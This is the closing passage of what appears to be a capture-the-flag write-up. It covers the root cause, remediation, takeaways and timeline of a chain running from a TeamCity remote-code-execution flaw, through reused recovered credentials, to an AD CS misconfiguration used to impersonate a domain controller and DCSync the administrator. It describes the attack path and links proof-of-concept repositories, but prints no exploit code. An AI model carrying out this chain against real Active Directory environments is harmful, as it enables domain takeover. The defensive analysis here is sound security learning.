| Subdomain fuzzing with standard top-1M wordlists (5K/20K/110K) | None of those lists prioritize hyphenated, organization-specific names like `devops-portal` | Read the target's own context clues (marketing copy, tech stack hints) to build a small, targeted wordlist instead of just scaling up a generic one |
| Enumerating Kerberos/LDAP/SMB directly while the web path was still unclear | Pure rabbit hole — nothing actionable came out of it | Don't abandon a promising lead (the web service) for unrelated services just because progress feels slow |
| BloodHound ACL analysis from `l.dustiness` | No outbound ACL edges to Administrator or Domain Admins exist in this environment | An empty ACL graph only rules out *ACL-based* privesc — always check AD CS separately with Certipy |

## 6. Root Cause

Two separate weaknesses chained together to produce full domain compromise:

1. **TeamCity on `devops-portal` was unpatched and internet-facing**, exposing CVE-2026-63077 (unauthenticated RCE via the build-agent polling protocol), and its VCS Root credentials were stored with TeamCity's default "scrambling" (a fixed, publicly known 3DES key) instead of a custom encryption key — so anyone with filesystem access to the TeamCity server could recover real plaintext secrets.
2. **That recovered password was reused** by the real user `l.dustiness` for their domain/WinRM login, turning a service-account compromise into a genuine foothold.
3. **The Certificate Authority `DARKNESS-CA` had `EDITF_ENABLECHASECLIENTDC` enabled**, letting it trust a client-supplied "chase DC" hint when resolving the requester's identity for the `Machine` certificate template — the exact flaw behind CVE-2026-54121 ("Certighost") — allowing any authenticated domain user to obtain a certificate impersonating `DC01$` and pivot that into DCSync.

**Real-world parallel:** Both CVEs here are real, patched 2026 vulnerabilities — CVE-2026-63077 was patched by JetBrains in TeamCity 2025.11.7/2026.1.3, and CVE-2026-54121 ("Certighost") was patched by Microsoft's July 2026 security updates after being reported by Aniq Fakhrul and Muhammad Ali. The pattern of "exposed internal DevOps tool → credential harvesting → password reuse → AD CS misconfiguration → DCSync" mirrors a huge number of real-world breach post-mortems; none of the individual steps here are exotic, which is exactly why the chain is worth understanding end to end.

## 7. How to Prevent It (Defense Perspective)

### Remediation Recommendations

| Priority | Fix | Type | Effort |
|---|---|---|---|
| [CRITICAL] Immediate | Patch TeamCity to 2025.11.7 / 2026.1.3 or later (fixes CVE-2026-63077); don't expose the build-agent polling endpoint to the public internet | Fix | Low |
| [CRITICAL] Immediate | Apply Microsoft's July 2026 security update to every CA server (fixes CVE-2026-54121 / Certighost) | Fix | Low |
| [HIGH] Short-term | Configure a custom TeamCity encryption key (`config/encryption-config.xml`) instead of relying on the default scrambling scheme for VCS/secret parameters | Mitigation | Medium |
| [HIGH] Short-term | Enforce unique passwords between service accounts and real domain users — no reuse, ever | Hardening | Medium |
| [MEDIUM] Long-term | Periodically audit AD CS with Certipy/PingCastle for dangerous `EditFlags`, template misconfigurations, and excessive enrollment rights | Process | Medium |

**Example hardening command (disable the vulnerable CA flag going forward):**
```powershell
# Clear EDITF_ENABLECHASECLIENTDC from the CA policy module, then restart the service
certutil -setreg policy\EditFlags -EDITF_ENABLECHASECLIENTDC
net stop certsvc && net start certsvc
```
*(Treat this as a general hardening pointer, not an official vendor patch command — always validate against Microsoft's own advisory for your CA's exact configuration before changing production settings.)*

## 8. Key Takeaways

- ✅ When generic wordlists dry up, use the target's own context (marketing copy, visible tech stack) to guess organization-specific naming — it beats brute-forcing blindly.
- ✅ TeamCity's default "scrambled" secrets are reversible 3DES, not real encryption — always set a custom key for anything handling real credentials.
- ✅ Password reuse between a service account and a real domain user is still one of the fastest lateral-movement tricks in the book.
- ✅ A clean BloodHound ACL graph doesn't mean there's no privesc path — AD CS is its own attack surface and deserves a dedicated look with Certipy.
- ✅ `EDITF_ENABLECHASECLIENTDC` plus a template that makes the CA infer the requester's DNS identity is a direct line to Domain Controller impersonation (CVE-2026-54121).

## 9. Short Timeline

| Date | Activity |
|---|---|
| 2026-12-12 | Initial nmap sweep against the target; AD DS + web service confirmed |
| 2026-12-18 | Resumed on a fresh instance IP; full service scan, discovered `devops-portal` (TeamCity 2026.1.2), exploited CVE-2026-63077 for a foothold as `svc_teamcity` |
| 2026-12-19 | Decrypted TeamCity VCS credentials, reused them to reach `l.dustiness` via WinRM (user.txt); enumerated AD CS with Certipy; exploited CVE-2026-54121 ("Certighost") to impersonate `DC01$`, DCSync'd Administrator, and obtained root.txt |

## References

1. NVD. *CVE-2026-63077 Detail*. 2026. https://nvd.nist.gov/vuln/detail/CVE-2026-63077 — accessed 2026-12-19
2. JetBrains. *Critical Security Issue Affecting TeamCity On-Premises (CVE-2026-63077)*. 2026. https://blog.jetbrains.com/teamcity/2026/07/cve-2026-63077/ — accessed 2026-12-19
3. JetBrains. *TeamCity Security Notes — secure value scrambling and custom encryption keys*. https://www.jetbrains.com/help/teamcity/security-notes.html — accessed 2026-12-19
4. Microsoft Defender Blog. *Detecting CVE-2026-54121 (Certighost) with Microsoft Defender*. 2026. https://techcommunity.microsoft.com/blog/microsoftthreatprotectionblog/detecting-cve-2026-54121-certighost-with-microsoft-defender/4542861 — accessed 2026-12-19
5. The Hacker News. *Certighost Exploit Lets Low-Privileged Active Directory Users Impersonate a Domain Controller*. 2026. https://thehackernews.com/2026/07/certighost-exploit-lets-low-privileged.html — accessed 2026-12-19
6. sfewer-r7. *CVE-2026-63077 PoC (TeamCity unauthenticated RCE)*. GitHub. https://github.com/sfewer-r7/CVE-2026-63077
7. aniqfakhrul / h0j3n. *CVE-2026-54121 — Certighost PoC*. GitHub. https://github.com/aniqfakhrul/CVE-2026-54121
8. CWE/MITRE ATT&CK terms referenced: CWE-502 (Deserialization of Untrusted Data), CWE-285 (Improper Authorization), T1190 (Exploit Public-Facing Application), T1552 (Unsecured Credentials), T1558 (Steal or Forge Kerberos Tickets), T1003.006 (OS Credential Dumping: DCSync), T1550.002 (Pass the Hash)
